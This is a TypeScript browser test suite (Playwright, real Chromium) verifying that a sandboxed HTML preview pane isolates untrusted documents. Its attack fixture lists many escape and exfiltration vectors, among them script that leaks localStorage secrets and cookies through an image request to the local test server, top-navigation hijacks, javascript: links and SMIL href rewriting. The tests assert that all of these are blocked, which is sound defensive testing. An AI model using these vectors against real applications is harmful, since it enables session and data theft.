/**
 * Browser-level tests for read-only HTML previews, in real Chromium (Playwright).
 *
 * A local server plays the app: it serves a parent page that holds app state (a
 * DOM probe, a `window` marker, a `localStorage` secret, a cookie) and embeds a
 * document exactly as `HtmlPreviewPane` does — an iframe with the real
 * `HTML_PREVIEW_SANDBOX` and a `srcdoc` from the real `buildSandboxedSrcdoc`.
 * Every other request the server sees is logged, so "no network" is measured,
 * not assumed. Kept out of `npm test`: run `npm run test:browser`.
 */
import { readFileSync } from 'node:fs';
import http from 'node:http';
import { createRequire } from 'node:module';
import type { AddressInfo } from 'node:net';
import path from 'node:path';

import { JSDOM } from 'jsdom';
import { chromium, type Browser, type BrowserContext, type Frame, type Page } from 'playwright';
import { build as viteBuild } from 'vite';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';

import { buildSandboxedSrcdoc, HTML_PREVIEW_CSP, HTML_PREVIEW_SANDBOX } from '../src/html/sandbox';

// The builder runs in Node here, so hand it jsdom's (inert) HTML parser.
const parser = new new JSDOM('').window.DOMParser();
const build = (source: string) => buildSandboxedSrcdoc(source, parser);

let browser: Browser;
let server: http.Server;
let origin = '';
let parentHtml = '';
let parentLoads = 0;
const requests: string[] = [];

beforeAll(async () => {
  server = http.createServer((req, res) => {
    if (req.url === '/parent' && req.headers['sec-fetch-dest'] === 'document') {
      parentLoads += 1;
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(parentHtml);
      return;
    }
    requests.push(`${req.method} ${req.url} (${req.headers['sec-fetch-dest'] ?? '?'})`);
    if (req.url?.startsWith('/api/')) {
      // A stand-in for the vault API a script would try to reach.
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ success: true, data: [{ name: 'secret.md', path: 'secret.md' }] }));
      return;
    }
    res.writeHead(200, { 'Content-Type': 'text/plain' });
    res.end('ok');
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  browser = await chromium.launch();
});

afterAll(async () => {
  await browser?.close();
  await new Promise<void>((resolve) => server?.close(() => resolve()));
});

const escapeAttribute = (value: string) => value.replace(/&/g, '&amp;').replace(/"/g, '&quot;');

/** The "app": state worth stealing, plus the preview frame set up like the real pane. */
function parentPage(srcdoc: string): string {
  return `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Preview host</title>
<link rel="icon" href="data:,">
<style>
  :root { color-scheme: dark; }
  @media (prefers-color-scheme: light) { :root { color-scheme: light; } }
  body { margin: 0; font-family: monospace; }
  #probe { color: rgb(1, 2, 3); background-color: rgb(4, 5, 6); font-family: monospace; }
  iframe { display: block; width: 900px; height: 600px; border: 0; background: Canvas; }
</style>
</head>
<body>
<div id="probe">app state</div>
<iframe id="doc" title="HTML preview" sandbox="${HTML_PREVIEW_SANDBOX}" referrerpolicy="no-referrer" srcdoc="${escapeAttribute(srcdoc)}"></iframe>
<script>
  localStorage.setItem('secret', 'parent-secret');
  document.cookie = 'session=parent-cookie; path=/';
  window.__swapDocument = (next) => document.getElementById('doc').setAttribute('srcdoc', next);
</script>
</body>
</html>`;
}

interface Harness {
  context: BrowserContext;
  page: Page;
  frame: () => Frame;
  popups: string[];
  dialogs: string[];
}

async function openPreview(
  srcdoc: string,
  colorScheme: 'light' | 'dark' = 'dark',
): Promise<Harness> {
  requests.length = 0;
  parentLoads = 0;
  parentHtml = parentPage(srcdoc);

  const context = await browser.newContext({ colorScheme });
  const page = await context.newPage();
  // Registered after the initial page exists, so only *new* pages count.
  const popups: string[] = [];
  context.on('page', (popup) => popups.push(popup.url()));
  const dialogs: string[] = [];
  page.on('dialog', (dialog) => {
    dialogs.push(dialog.message());
    void dialog.dismiss();
  });

  await page.goto(`${origin}/parent`);
  await page.frameLocator('#doc').locator('body').waitFor({ state: 'attached' });
  // Set after load: a reload or navigation of the app page would wipe it.
  await page.evaluate(() => {
    (window as unknown as { __marker: string }).__marker = 'untouched';
  });
  const frame = () => {
    const child = page.frames().find((candidate) => candidate !== page.mainFrame());
    if (!child) {
      throw new Error('preview frame is gone');
    }
    return child;
  };
  return { context, page, frame, popups, dialogs };
}

/** Let anything asynchronous (late loads, refreshes, popups) surface before asserting. */
const settle = (page: Page, ms = 600) => page.waitForTimeout(ms);

async function expectAppUntouched({ page, frame, popups, dialogs }: Harness): Promise<void> {
  expect(requests).toEqual([]);
  expect(parentLoads).toBe(1);
  expect(page.url()).toBe(`${origin}/parent`);
  expect(await page.evaluate(() => (window as unknown as { __marker?: string }).__marker)).toBe(
    'untouched',
  );
  expect(await page.textContent('#probe')).toBe('app state');
  expect(await page.getAttribute('#doc', 'sandbox')).toBe('');
  expect(popups).toEqual([]);
  expect(page.context().pages()).toHaveLength(1);
  expect(dialogs).toEqual([]);
  expect(frame().url()).toMatch(/^about:srcdoc(#.*)?$/);
}

/** Probes run from inside the frame (Playwright's utility world). */
async function frameIsolation(frame: Frame) {
  return frame.evaluate(() => {
    const attempt = (fn: () => unknown) => {
      try {
        fn();
        return 'allowed';
      } catch (error) {
        return (error as Error).name;
      }
    };
    return {
      origin: self.origin,
      parentDocument: attempt(() => window.parent.document.body),
      topDocument: attempt(() => window.top?.document.body),
      localStorage: attempt(() => window.localStorage.length),
      sessionStorage: attempt(() => window.sessionStorage.length),
      cookie: attempt(() => document.cookie),
      scriptMarkers: [
        document.documentElement.dataset.pwned,
        document.body.dataset.pwned,
        document.body.dataset.clicked,
      ].filter(Boolean),
    };
  });
}

/** Every way we know for a document to run code, phone home, or escape its frame. */
function attackDocument(): string {
  const at = origin;
  return `<!DOCTYPE html>
<html>
<head>
<base href="${at}/x-author-base/" target="_top">
<meta http-equiv="refresh" content="0;url=${at}/x-meta-refresh">
<link rel="stylesheet" href="${at}/x-link-stylesheet">
<link rel="prefetch" href="${at}/x-link-prefetch">
<link rel="preload" as="image" href="${at}/x-link-preload">
<link rel="icon" href="${at}/x-link-icon">
<style>
  @import url('${at}/x-css-import');
  .bg { background-image: url('${at}/x-css-background'); }
  @font-face { font-family: Leak; src: url('${at}/x-css-font'); }
  .font { font-family: Leak; }
</style>
<script>
  document.documentElement.dataset.pwned = 'script';
  try { parent.document.getElementById('probe').textContent = 'pwned'; } catch (e) {}
  try { top.location = '${at}/x-top-location'; } catch (e) {}
  fetch('/api/tree');
  fetch('${at}/api/tree');
  try { new Image().src = '${at}/x-exfiltrate?' + localStorage.getItem('secret') + document.cookie; } catch (e) {}
  try { window.open('${at}/x-window-open'); } catch (e) {}
  alert('alert from the document');
</script>
<script type="module">import '${at}/x-module';</script>
</head>
<body background="${at}/x-body-background" onload="document.body.dataset.pwned = 'onload'">
<h1 id="title">Attack fixture</h1>
<img src="${at}/x-img" alt="">
<img src="data:," onerror="document.body.dataset.pwned = 'onerror'; fetch('${at}/x-onerror')" alt="">
<img srcset="${at}/x-srcset 2x" alt="">
<picture><source srcset="${at}/x-picture-source"><img alt=""></picture>
<input type="image" src="${at}/x-input-image" alt="go">
<div class="bg font">background + font</div>
<iframe src="${at}/x-iframe"></iframe>
<iframe srcdoc="<img src='${at}/x-nested-srcdoc-img'>"></iframe>
<object data="${at}/x-object"></object>
<embed src="${at}/x-embed">
<video src="${at}/x-video" autoplay muted></video>
<audio src="${at}/x-audio" autoplay></audio>
<svg width="20" height="20"><image href="${at}/x-svg-image" width="10" height="10"/><use href="${at}/x-svg-use#a"/></svg>
<form id="form" action="${at}/x-form" method="post"><input name="q" value="secret"><button id="submit" type="submit">Submit</button></form>
<p>
<a id="link-top" href="${at}/x-link-top" target="_top">top</a>
<a id="link-parent" href="${at}/x-link-parent" target="_parent">parent</a>
<a id="link-blank" href="${at}/x-link-blank" target="_blank">blank</a>
<a id="link-self" href="${at}/x-link-self" target="_self">self</a>
<a id="link-none" href="${at}/x-link-none">no target</a>
<a id="link-relative" href="x-link-relative">relative</a>
<a id="link-root-relative" href="/x-link-root-relative">root relative</a>
<a id="link-external" href="${at.replace('127.0.0.1', 'localhost')}/x-link-external">external</a>
<a id="link-javascript" href="javascript:fetch('${at}/x-javascript-url')">javascript</a>
<a id="link-ping" href="#section" ping="${at}/x-ping">ping</a>
<button id="handler" type="button" onclick="document.body.dataset.clicked = 'yes'; fetch('${at}/x-onclick')">handler</button>
</p>
<div><template shadowrootmode="open"><a id="link-shadow" href="${at}/x-shadow-link" target="_self">shadow</a><img src="${at}/x-shadow-img" alt=""></template></div>
<!-- SVG animation (SMIL) runs without scripts: it must not re-point a link after its target is pinned. -->
<svg xmlns:xlink="http://www.w3.org/1999/xlink" width="500" height="24">
<a id="smil-href" href="#section"><set attributeName="href" to="${at}/x-smil-href"/><rect width="90" height="24"/></a>
<a id="smil-target" href="${at}/x-smil-target"><set attributeName="target" to="_self"/><rect x="100" width="90" height="24"/></a>
<a id="smil-xlink-href" xlink:href="#section"><animate attributeName="xlink:href" values="${at}/x-smil-xlink-href;${at}/x-smil-xlink-href" dur="60s"/><rect x="200" width="90" height="24"/></a>
<a id="smil-no-href"><set attributeName="href" to="${at}/x-smil-no-href"/><rect x="300" width="90" height="24"/></a>
<a id="smil-remote" href="#section"><rect x="400" width="90" height="24"/></a>
<set href="#smil-remote" attributeName="href" to="${at}/x-smil-remote"/>
</svg>
<h2 id="section">Section</h2>
</body>
</html>`;
}

/** The browser layer alone: CSP + srcdoc base injected, author markup left as is. */
function withoutSanitizer(source: string): string {
  return source.replace(
    '<head>',
    `<head><meta http-equiv="Content-Security-Policy" content="${HTML_PREVIEW_CSP}"><base href="about:srcdoc" target="_blank">`,
  );
}

/** Click a control inside the preview, then give any consequence time to happen. */
async function clickInFrame(harness: Harness, selector: string): Promise<void> {
  await harness.page.frameLocator('#doc').locator(selector).click({ timeout: 10000 });
  await settle(harness.page, 150);
}

describe('sandboxed HTML preview — security (real Chromium)', () => {
  it('isolates the current and proposed HTML previews from each other and the app', async () => {
    const harness = await openPreview(build(attackDocument()));
    try {
      const proposed = build(attackDocument().replace('Attack fixture', 'Proposed report'));
      await harness.page.evaluate((srcdoc) => {
        const current = document.querySelector('#doc')!;
        const next = current.cloneNode(false) as HTMLIFrameElement;
        next.id = 'proposed';
        next.srcdoc = srcdoc;
        current.after(next);
      }, proposed);
      const page = harness.page;
      expect(await page.frameLocator('#doc').locator('#title').textContent()).toBe(
        'Attack fixture',
      );
      expect(await page.frameLocator('#proposed').locator('#title').textContent()).toBe(
        'Proposed report',
      );
      await settle(page);
      expect(await page.getAttribute('#proposed', 'sandbox')).toBe('');
      const frames = page.mainFrame().childFrames();
      expect(frames).toHaveLength(2);
      for (const frame of frames) {
        expect(await frameIsolation(frame)).toMatchObject({
          origin: 'null',
          parentDocument: 'SecurityError',
          scriptMarkers: [],
        });
        expect(
          await frame.evaluate(() => {
            try {
              const sibling = parent.frames[0] === window ? parent.frames[1] : parent.frames[0];
              return sibling.document.title;
            } catch (error) {
              return (error as Error).name;
            }
          }),
        ).toBe('SecurityError');
      }
      await expectAppUntouched(harness);
    } finally {
      await harness.context.close();
    }
  });

  it('runs no script, loads nothing, and cannot escape — even when every control is clicked', async () => {
    const harness = await openPreview(build(attackDocument()));
    try {
      const preview = harness.page.frameLocator('#doc');
      await expect(preview.locator('#title').textContent()).resolves.toBe('Attack fixture');

      for (const selector of [
        '#submit',
        '#link-top',
        '#link-parent',
        '#link-blank',
        '#link-self',
        '#link-none',
        '#link-relative',
        '#link-root-relative',
        '#link-external',
        '#link-javascript',
        '#handler',
        '#link-shadow',
        '#link-ping',
        '#smil-href',
        '#smil-target',
        '#smil-xlink-href',
        '#smil-no-href',
        '#smil-remote',
      ]) {
        await clickInFrame(harness, selector);
      }
      await settle(harness.page);

      await expectAppUntouched(harness);
      expect(await frameIsolation(harness.frame())).toEqual({
        origin: 'null',
        parentDocument: 'SecurityError',
        topDocument: 'SecurityError',
        localStorage: 'SecurityError',
        sessionStorage: 'SecurityError',
        cookie: 'SecurityError',
        scriptMarkers: [],
      });
      // The author's form is still shown, it just can't go anywhere.
      await expect(preview.locator('#form input').inputValue()).resolves.toBe('secret');
    } finally {
      await harness.context.close();
    }
  });

  it('holds with the sanitiser bypassed: sandbox + CSP alone block scripts, loads, forms, popups, and escapes', async () => {
    // Defense in depth: the browser layer must hold on its own. Only links that
    // target the frame itself — explicit `target="_self"` (#link-self,
    // #link-shadow) and SVG links re-pointed by SMIL (#smil-*) — can navigate
    // it on a click; neutralising those is the sanitiser's one security job,
    // proven by the test above.
    const harness = await openPreview(withoutSanitizer(attackDocument()));
    try {
      await expect(harness.page.frameLocator('#doc').locator('#title').textContent()).resolves.toBe(
        'Attack fixture',
      );

      for (const selector of [
        '#submit',
        '#link-top',
        '#link-parent',
        '#link-blank',
        '#link-none',
        '#link-relative',
        '#link-root-relative',
        '#link-external',
        '#link-javascript',
        '#handler',
        '#link-ping',
      ]) {
        await clickInFrame(harness, selector);
      }
      await settle(harness.page);

      await expectAppUntouched(harness);
      expect(await frameIsolation(harness.frame())).toMatchObject({
        origin: 'null',
        parentDocument: 'SecurityError',
        localStorage: 'SecurityError',
        cookie: 'SecurityError',
        scriptMarkers: [],
      });
    } finally {
      await harness.context.close();
    }
  });
});

/** Bundle a viewer entry in memory. Parsing and rendering run in Chromium. */
async function bundleViewer(source: string) {
  const entry = path.resolve(__dirname, 'preview-entry.tsx');
  const result = await viteBuild({
    configFile: false,
    publicDir: false,
    logLevel: 'silent',
    esbuild: { jsx: 'automatic' },
    plugins: [
      {
        name: 'preview-entry',
        resolveId: (id) => (id === entry ? entry : null),
        load: (id) => (id === entry ? source : null),
      },
    ],
    build: {
      write: false,
      rollupOptions: {
        input: entry,
        // The app lazy-loads the Markdown renderer. No fixture renders Mermaid.
        external: ['mermaid'],
        output: { format: 'iife', inlineDynamicImports: true },
      },
    },
  });
  const output = Array.isArray(result) ? result[0] : result;
  if (!('output' in output)) throw new Error('Expected an in-memory preview bundle');
  return output.output[0].code;
}

describe('HTML wikilinks (real Chromium)', () => {
  it('opens a report from Markdown and returns via its backlink without frame requests', async () => {
    const bundle = await bundleViewer(`
      import { createRoot } from 'react-dom/client';
      import { MemoryRouter } from 'react-router-dom';
      import { App } from '../src/App';
      createRoot(document.getElementById('root')).render(<MemoryRouter><App /></MemoryRouter>);
    `);
    parentHtml = '<!DOCTYPE html><link rel="icon" href="data:,"><div id="root"></div>';
    const context = await browser.newContext();
    try {
      const page = await context.newPage();
      await page.goto(`${origin}/parent`);
      const note = { path: 'index.md', name: 'index.md', format: 'markdown', isDirectory: false };
      const report = {
        path: 'reports/q3.html',
        name: 'q3.html',
        format: 'html',
        isDirectory: false,
      };
      const frameRequests: string[] = [];
      await context.route('**/*', (route) => {
        const request = route.request();
        if (request.frame() !== page.mainFrame()) {
          frameRequests.push(request.url());
          return route.abort();
        }
        const url = new URL(request.url());
        const target = url.searchParams.get('path');
        let data: unknown = [];
        if (url.pathname === '/api/tree') {
          data = [
            note,
            { path: 'reports', name: 'reports', isDirectory: true, children: [report] },
          ];
        } else if (url.pathname === '/api/file' && target === note.path) {
          data = { ...note, content: '[[reports/q3.html|Quarterly results]]' };
        } else if (url.pathname === '/api/file' && target === report.path) {
          data = { ...report, content: '<h1>Q3 results</h1><img src="/blocked.png">' };
        } else if (url.pathname === '/api/backlinks' && target === report.path) {
          data = [note];
        }
        return route.fulfill({ json: { success: true, data } });
      });
      await page.addScriptTag({ content: bundle });
      await page.getByRole('treeitem', { name: /index\.md/ }).click();
      const link = page.getByRole('link', { name: 'Quarterly results' });
      await link.click();
      const frame = page.frameLocator('.html-preview-frame');
      expect(await frame.locator('h1').textContent()).toBe('Q3 results');
      expect(await page.getByTitle('q3.html — HTML preview').getAttribute('sandbox')).toBe('');
      await page
        .getByRole('region', { name: 'Backlinks' })
        .getByRole('button', { name: /index\.md/ })
        .click();
      await link.waitFor();
      expect(frameRequests).toEqual([]);
      expect(page.url()).toBe(`${origin}/parent`);
    } finally {
      await context.close();
    }
  });
});

function bundlePane() {
  return bundleViewer(`
    import { createRoot } from 'react-dom/client';
    import { HtmlPreviewPane } from '../src/components/HtmlPreviewPane';
    createRoot(document.getElementById('root')).render(
      <HtmlPreviewPane filePath="reports/test.htm" source={window.report} />
    );
  `);
}

describe('HTML viewer controls (real Chromium)', () => {
  it('renders a folder report with only app-initiated asset requests and inert frame links', async () => {
    const bundle = await bundlePane();
    // Use the real WOFF2 shipped with the web workspace's existing KaTeX dependency.
    const katex = createRequire(import.meta.url).resolve('katex');
    const font = readFileSync(path.join(path.dirname(katex), 'fonts/KaTeX_Main-Regular.woff2'));
    const png = Buffer.from(
      'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=',
      'base64',
    );
    const folder = new Map<string, { contentType: string; body: string | Buffer }>([
      [
        'reports/css/report.css',
        {
          contentType: 'text/css',
          body: `@font-face { font-family: Report; src: url(../fonts/main.woff2) format("woff2"); }
          h1 { font-family: Report; color: rgb(12, 34, 56); background-image: url(../dot.png); }
          /* </style><a id="injected" target="_self" href="/escape">escape</a> */`,
        },
      ],
      ['reports/fonts/main.woff2', { contentType: 'font/woff2', body: font }],
      ['reports/dot.png', { contentType: 'image/png', body: png }],
    ]);

    parentHtml = '<!doctype html><link rel="icon" href="data:,"><div id="root"></div>';
    requests.length = 0;
    parentLoads = 0;
    const context = await browser.newContext();
    try {
      const page = await context.newPage();
      await page.goto(`${origin}/parent`);
      const appRequests: string[] = [];
      const frameRequests: string[] = [];
      // Observe actual network dispatch, excluding CSP-blocked request events.
      await context.route('**/*', (route) => {
        const request = route.request();
        const url = new URL(request.url());
        if (request.frame() !== page.mainFrame()) {
          frameRequests.push(request.url());
          return route.abort();
        }
        appRequests.push(request.method() + ' ' + request.url());
        const asset = folder.get(url.searchParams.get('path') ?? '');
        if (url.origin !== origin || url.pathname !== '/api/asset' || !asset) return route.abort();
        return route.fulfill({
          ...asset,
          headers: {
            'Content-Security-Policy': 'sandbox',
            'X-Content-Type-Options': 'nosniff',
          },
        });
      });
      await page.evaluate(
        (source) => {
          (window as unknown as { report: string }).report = source;
        },
        `<link rel="stylesheet" href="css/report.css">
        <h1>Report</h1><img id="dot" src="dot.png">
        <img src="${origin}/blocked.png"><img src="//${new URL(origin).host}/also-blocked.png">
        <a id="note" href="../notes.md" target="_self">Open note</a>`,
      );
      await page.addScriptTag({ content: bundle });
      const preview = page.frameLocator('.html-preview-frame');
      await preview.locator('#dot').waitFor();
      const frame = page.frames().find((child) => child.parentFrame() === page.mainFrame());
      if (!frame) throw new Error('Missing HTML preview');
      expect(
        await frame.evaluate(async () => {
          const image = document.querySelector<HTMLImageElement>('#dot')!;
          await image.decode();
          const faces = await document.fonts.load('16px Report', 'Report');
          const style = getComputedStyle(document.querySelector('h1')!);
          return {
            width: image.naturalWidth,
            image: image.src.startsWith('data:image/png;base64,'),
            background: style.backgroundImage.includes('data:image/png;base64,'),
            color: style.color,
            fonts: faces.map((face) => face.status),
            injected: !!document.querySelector('#injected'),
            origin: self.origin,
          };
        }),
      ).toEqual({
        width: 1,
        image: true,
        background: true,
        color: 'rgb(12, 34, 56)',
        fonts: ['loaded'],
        injected: false,
        origin: 'null',
      });
      expect(await page.locator('.html-preview-frame').getAttribute('sandbox')).toBe('');
      await preview.locator('#note').click();
      await settle(page);
      expect(frame.url()).toBe('about:srcdoc');
      expect(context.pages()).toHaveLength(1);
      expect(frameRequests).toEqual([]);
      expect(appRequests.sort()).toEqual(
        Array.from(
          folder.keys(),
          (file) => `GET ${origin}/api/asset?path=${encodeURIComponent(file)}`,
        ).sort(),
      );
      expect(requests).toEqual([]);
      expect(parentLoads).toBe(1);
    } finally {
      await context.close();
    }
  });

  it('keeps the attack document isolated at every width and in native full screen', async () => {
    const bundle = await bundlePane();
    // Load the app's real layout rules without its unrelated external font import.
    const css = readFileSync(path.resolve(__dirname, '../src/styles.css'), 'utf8').replace(
      /^@import .*$/gm,
      '',
    );
    parentHtml = `<!DOCTYPE html><link rel="icon" href="data:,"><style>${css}</style>
      <div id="root" style="width: 960px"></div>`;
    requests.length = 0;
    parentLoads = 0;
    const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
    try {
      const page = await context.newPage();
      await page.goto(`${origin}/parent`);
      const network: string[] = [];
      // Playwright's request event also fires for loads rejected by CSP.
      // Intercept at the network boundary and keep the server log as a second check.
      await context.route('**/*', (route) => {
        network.push(route.request().url());
        return route.continue();
      });
      const source = attackDocument().replace(
        '<head>',
        `<head>
        <title>Viewer test</title><meta name="description" content="Width checks">
        <meta name="theme-color" content="teal">
        <style>
          @media (width: 390px) { #title { background-image: url('${origin}/x-phone'); } }
          @media (width: 768px) { #title { background-image: url('${origin}/x-tablet'); } }
          @media (width: 1280px) { #title { background-image: url('${origin}/x-desktop'); } }
        </style>`,
      );
      await page.evaluate((html) => {
        (window as unknown as { report: string }).report = html;
      }, source);
      await page.addScriptTag({ content: bundle });
      const iframe = page.getByTitle('Viewer test — HTML preview');
      await page.frameLocator('.html-preview-frame').locator('#title').waitFor();
      const frame = page.frames().find((child) => child.parentFrame() === page.mainFrame());
      if (!frame) throw new Error('Missing HTML preview');
      expect(await iframe.getAttribute('sandbox')).toBe('');
      expect(await iframe.getAttribute('allowfullscreen')).toBeNull();
      expect(await iframe.getAttribute('allow')).toBeNull();
      expect(await page.getByText('Width checks').isVisible()).toBe(true);
      expect(
        await page
          .locator('.html-pane__frame')
          .evaluate((el) => getComputedStyle(el).borderTopColor),
      ).toBe('rgb(0, 128, 128)');
      const button = (name: string) => page.getByRole('button', { name, exact: true });
      const isFullscreen = () =>
        page.evaluate(
          () => document.fullscreenElement === document.querySelector('.html-pane--preview'),
        );
      const viewport = page.locator('.html-pane__viewport');

      const checkWidth = async (width: number) => {
        await expect
          .poll(() =>
            frame!.evaluate(
              (px) => window.innerWidth === px && matchMedia(`(width: ${px}px)`).matches,
              width,
            ),
          )
          .toBe(true);
        await settle(page, 100);
        expect(network).toEqual([]);
        expect(requests).toEqual([]);
      };

      expect(await button('Fit').getAttribute('aria-pressed')).toBe('true');
      await checkWidth(958);
      for (const fullscreen of [false, true]) {
        if (fullscreen) {
          await button('Full screen').press('Enter');
          await expect.poll(isFullscreen).toBe(true);
          await button('Exit full screen').waitFor();
        }
        for (const [label, width] of [
          ['Desktop 1280', 1280],
          ['Tablet 768', 768],
          ['Phone 390', 390],
        ] as const) {
          await button(label).click();
          await checkWidth(width);
          // Wider than the pane: painted smaller, never cropped or scrolled sideways.
          expect(await viewport.evaluate((el) => el.scrollWidth <= el.clientWidth)).toBe(true);
          const box = (await iframe.boundingBox())!;
          const area = (await viewport.boundingBox())!;
          expect(box.width).toBeCloseTo(Math.min(width, area.width - 2), 0);
          expect(box.height).toBeCloseTo(area.height - 2, 0);
          expect(box.x + box.width / 2).toBeCloseTo(area.x + area.width / 2, 0);
          expect(await page.getByText(/^Scaled to/).count()).toBe(width > area.width - 2 ? 1 : 0);
        }
        await button('Fit').click();
        await checkWidth(await viewport.evaluate((el) => el.clientWidth - 2));
      }
      await page.keyboard.press('Escape');
      await expect.poll(() => page.evaluate(() => document.fullscreenElement === null)).toBe(true);
      await checkWidth(958);
      await settle(page);
      expect(await frameIsolation(frame)).toMatchObject({
        origin: 'null',
        parentDocument: 'SecurityError',
        scriptMarkers: [],
      });
      expect(frame.url()).toBe('about:srcdoc');
      expect(parentLoads).toBe(1);
      expect(network).toEqual([]);
      expect(requests).toEqual([]);
    } finally {
      await context.close();
    }
  });
});

describe('HTML folder gallery (real Chromium)', () => {
  it('isolates every attack thumbnail and only lets the app read visible documents', async () => {
    const bundle = await bundleViewer(`
      import { createRoot } from 'react-dom/client';
      import { FolderGallery } from '../src/components/FolderGallery';
      createRoot(document.getElementById('root')).render(
      <FolderGallery
        folder={{ name: 'Reports', path: 'Reports', isDirectory: true,
          children: ['a.html', 'b.htm', 'c.html', 'd.htm'].map(name => ({
            name, path: 'Reports/' + name, isDirectory: false, format: 'html'
          })) }}
        onOpen={path => document.getElementById('opened').textContent = path}
        onClose={() => {}}
      />
      );
    `);
    const css = readFileSync(path.resolve(__dirname, '../src/styles.css'), 'utf8').replace(
      /^@import .*$/gm,
      '',
    );
    // Two columns, with the second row clipped out of the scrollport.
    parentHtml = `<!DOCTYPE html><link rel="icon" href="data:,"><style>${css}</style>
      <div id="probe">app state</div><div id="opened"></div>
      <div id="root" style="width: 600px; height: 240px; overflow: auto"></div>`;
    requests.length = 0;
    parentLoads = 0;
    const context = await browser.newContext();
    try {
      const page = await context.newPage();
      await page.goto(`${origin}/parent`);
      const reads: string[] = [];
      const unexpected: string[] = [];
      const dialogs: string[] = [];
      page.on('dialog', (dialog) => {
        dialogs.push(dialog.message());
        void dialog.dismiss();
      });
      // Measure actual network traffic, excluding only the parent's file reads.
      await context.route('**/*', (route) => {
        const request = route.request();
        const url = new URL(request.url());
        const file = url.searchParams.get('path');
        if (
          url.origin === origin &&
          url.pathname === '/api/file' &&
          file &&
          request.method() === 'GET' &&
          request.resourceType() === 'fetch' &&
          request.frame() === page.mainFrame()
        ) {
          reads.push(file);
          return route.fulfill({
            json: {
              success: true,
              data: { path: file, format: 'html', content: attackDocument() },
            },
          });
        }
        unexpected.push(request.url());
        return route.abort();
      });
      await page.addScriptTag({ content: bundle });

      const cards = page.getByRole('listitem');
      const checkRow = async (first: number) => {
        for (const index of [first, first + 1]) {
          const iframe = cards.nth(index).locator('iframe');
          await iframe.contentFrame().locator('#title').waitFor();
          expect(await iframe.getAttribute('sandbox')).toBe('');
          expect(await iframe.getAttribute('allow')).toBeNull();
          expect(await iframe.getAttribute('allowfullscreen')).toBeNull();
          expect(await iframe.getAttribute('tabindex')).toBe('-1');
          expect(await iframe.evaluate((el) => getComputedStyle(el).pointerEvents)).toBe('none');
          expect(
            await iframe.evaluate((el) => el.getBoundingClientRect().width / el.clientWidth),
          ).toBeCloseTo(0.25);
          expect(
            await iframe.contentFrame().locator('head > meta').first().getAttribute('content'),
          ).toBe(HTML_PREVIEW_CSP);
        }
        await settle(page);
        expect(await page.locator('.folder-gallery__thumbnail iframe').count()).toBe(2);
        const frames = page.mainFrame().childFrames();
        expect(frames).toHaveLength(2);
        for (const frame of frames) {
          expect(frame.url()).toBe('about:srcdoc');
          expect(await frameIsolation(frame)).toMatchObject({
            origin: 'null',
            parentDocument: 'SecurityError',
            localStorage: 'SecurityError',
            cookie: 'SecurityError',
            scriptMarkers: [],
          });
        }
        expect(unexpected).toEqual([]);
        expect(requests).toEqual([]);
      };

      await checkRow(0);
      expect(reads.sort()).toEqual(['Reports/a.html', 'Reports/b.htm']);
      // A pointer over the frame hits the card. Native Enter opens the focused card.
      await cards.first().click({ position: { x: 50, y: 50 } });
      expect(await page.textContent('#opened')).toBe('Reports/a.html');
      await page.keyboard.press('ArrowRight');
      await page.keyboard.press('Enter');
      expect(await page.textContent('#opened')).toBe('Reports/b.htm');
      await page.keyboard.press('ArrowDown');
      await page.keyboard.press('Enter');
      expect(await page.textContent('#opened')).toBe('Reports/d.htm');
      await page.locator('#root').evaluate((root) => {
        root.scrollTop = root.scrollHeight;
      });
      await checkRow(2);
      expect(reads.sort()).toEqual([
        'Reports/a.html',
        'Reports/b.htm',
        'Reports/c.html',
        'Reports/d.htm',
      ]);
      expect(await page.textContent('#probe')).toBe('app state');
      expect(parentLoads).toBe(1);
      expect(context.pages()).toHaveLength(1);
      expect(dialogs).toEqual([]);
    } finally {
      await context.close();
    }
  });
});

const REPORT_A = `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Report A</title>
<style>
  body { margin: 0; padding: 24px; background-color: rgb(16, 32, 48); color: rgb(240, 224, 208); font-family: Georgia, serif; }
  h1 { color: rgb(255, 196, 0); letter-spacing: 2px; }
  .card { border: 2px solid rgb(255, 196, 0); border-radius: 12px; padding: 16px; }
  /* Tries to restyle the app; must stay inside the frame. */
  #probe, body, * { font-family: Georgia, serif; }
  #probe { color: rgb(255, 0, 0) !important; background-color: rgb(0, 255, 0) !important; }
</style>
</head>
<body>
<h1 id="title">Quarterly report</h1>
<div class="card">Revenue up 12%</div>
<p><a id="jump" href="#details">Jump to details</a></p>
<div style="height: 2400px"></div>
<h2 id="details">Details</h2>
</body>
</html>`;

const REPORT_B = `<!DOCTYPE html>
<html>
<head>
<title>Report B</title>
<style>
  body { margin: 0; padding: 8px; background-color: rgb(250, 250, 245); color: rgb(20, 20, 20); font-family: 'Courier New', monospace; }
  h1 { color: rgb(0, 102, 204); }
</style>
</head>
<body><h1 id="title">Incident review</h1><p>Second document.</p></body>
</html>`;

async function computedStyles(frame: Frame) {
  return frame.evaluate(() => {
    const body = getComputedStyle(document.body);
    const title = document.getElementById('title');
    return {
      title: document.title,
      background: body.backgroundColor,
      color: body.color,
      font: body.fontFamily,
      heading: title ? getComputedStyle(title).color : null,
      cards: document.querySelectorAll('.card').length,
    };
  });
}

async function probeStyles(page: Page) {
  return page.$eval('#probe', (probe) => {
    const style = getComputedStyle(probe);
    return { color: style.color, background: style.backgroundColor, font: style.fontFamily };
  });
}

describe('sandboxed HTML preview — presentation (real Chromium)', () => {
  for (const colorScheme of ['light', 'dark'] as const) {
    it(`renders each document with its own styles and never leaks them (${colorScheme})`, async () => {
      const harness = await openPreview(build(REPORT_A), colorScheme);
      try {
        const probeBefore = await probeStyles(harness.page);
        expect(probeBefore).toEqual({
          color: 'rgb(1, 2, 3)',
          background: 'rgb(4, 5, 6)',
          font: 'monospace',
        });

        expect(await computedStyles(harness.frame())).toEqual({
          title: 'Report A',
          background: 'rgb(16, 32, 48)',
          color: 'rgb(240, 224, 208)',
          font: 'Georgia, serif',
